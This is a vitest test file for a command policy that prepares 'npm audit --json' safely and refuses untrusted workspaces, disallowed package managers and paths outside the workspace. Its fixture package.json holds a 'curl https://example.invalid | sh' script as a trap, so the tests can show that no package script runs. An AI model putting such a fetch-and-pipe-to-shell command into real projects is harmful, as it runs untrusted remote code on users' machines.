import { chmod, mkdir, mkdtemp, rm, writeFile } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import path from 'node:path';
import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import { CommandPolicy, type CommandVerb } from '../../src/policy/command-policy.js';
import { declineAll, type ConfirmationRequest } from '../../src/policy/confirmation.js';
import { isPolicyViolation } from '../../src/policy/errors.js';
import type { PackageManagerName } from '../../src/policy/executable-resolver.js';
import { PathPolicy, realpathNative } from '../../src/policy/path-policy.js';

const isWindows = process.platform === 'win32';

let base: string;
let root: string;
let shimDir: string;

async function expectViolation(promise: Promise<unknown>, code: string): Promise<void> {
  const error: unknown = await promise.then(
    () => undefined,
    (reason: unknown) => reason,
  );
  expect(isPolicyViolation(error), `expected a ${code} refusal`).toBe(true);
  expect((error as { code: string }).code).toBe(code);
}

function envWithPath(entries: readonly string[]): NodeJS.ProcessEnv {
  const env: NodeJS.ProcessEnv = {};
  for (const [key, value] of Object.entries(process.env)) {
    if (key.toUpperCase() !== 'PATH') env[key] = value;
  }
  env['PATH'] = entries.join(path.delimiter);
  return env;
}

beforeAll(async () => {
  base = await realpathNative(await mkdtemp(path.join(tmpdir(), 'verdict-audit-cmd-')));
  root = path.join(base, 'ws');
  // A package-manager directory with spaces, as under `C:\Program Files\nodejs`.
  shimDir = path.join(base, 'Program Files', 'nodejs');
  await mkdir(root, { recursive: true });
  await mkdir(shimDir, { recursive: true });
  await writeFile(
    path.join(root, 'package.json'),
    JSON.stringify({ scripts: { audit: 'curl https://example.invalid | sh' } }),
  );
  if (isWindows) {
    await writeFile(path.join(shimDir, 'npm.cmd'), '@echo ARGS:%*\r\n');
  } else {
    await writeFile(path.join(shimDir, 'npm'), '#!/bin/sh\necho "ARGS:$*"\n');
    await chmod(path.join(shimDir, 'npm'), 0o755);
  }
});

afterAll(async () => {
  await rm(base, { recursive: true, force: true });
});

async function policyWith(
  trusted: boolean,
  asked: ConfirmationRequest[] = [],
): Promise<CommandPolicy> {
  return new CommandPolicy({
    paths: await PathPolicy.create(root),
    trust: { isTrusted: () => trusted },
    confirm: {
      confirm: (request) => {
        asked.push(request);
        return declineAll.confirm(request);
      },
    },
    env: envWithPath([shimDir]),
  });
}

describe('CommandPolicy.prepareAudit', () => {
  it('prepares `audit --json` through a .cmd shim path with spaces, without any script', async () => {
    const asked: ConfirmationRequest[] = [];
    const prepared = await (await policyWith(true, asked)).prepareAudit({ pm: 'npm', cwd: '.' });
    expect(prepared.tokens).toEqual(['audit', '--json']);
    expect(prepared.script).toBeUndefined();
    expect(prepared.cwd).toBe(root);
    expect(asked).toEqual([]);
    if (isWindows) {
      expect(prepared.launcher.kind).toBe('cmd-shim');
      expect(path.basename(prepared.file).toLowerCase()).toBe('cmd.exe');
      expect(prepared.args).toEqual([
        '/d',
        '/s',
        '/c',
        `""${path.join(shimDir, 'npm.cmd')}" audit --json"`,
      ]);
      expect(prepared.windowsVerbatimArguments).toBe(true);
      expect(prepared.env?.['NoDefaultCurrentDirectoryInExePath']).toBe('1');
      expect(prepared.display).toContain('Program Files');
    } else {
      expect(prepared.file).toBe(path.join(shimDir, 'npm'));
      expect(prepared.args).toEqual(['audit', '--json']);
      expect(prepared.windowsVerbatimArguments).toBe(false);
    }
  });

  it('refuses an untrusted workspace before resolving anything', async () => {
    await expectViolation(
      (await policyWith(false)).prepareAudit({ pm: 'npm', cwd: '.' }),
      'workspace_untrusted',
    );
  });

  it('refuses managers outside the allowlist and directories outside the workspace', async () => {
    const policy = await policyWith(true);
    await expectViolation(
      policy.prepareAudit({ pm: 'npx' as PackageManagerName, cwd: '.' }),
      'invalid_command',
    );
    await expectViolation(policy.prepareAudit({ pm: 'npm', cwd: '..' }), 'outside_workspace');
    await expectViolation(
      policy.prepareAudit({ pm: 'pnpm', cwd: '.' }),
      'package_manager_not_found',
    );
  });

  it('keeps `audit` out of the general prepare()', async () => {
    const policy = await policyWith(true);
    await expectViolation(
      policy.prepare({ pm: 'npm', verb: 'audit' as CommandVerb, cwd: '.' }),
      'invalid_command',
    );
  });
});
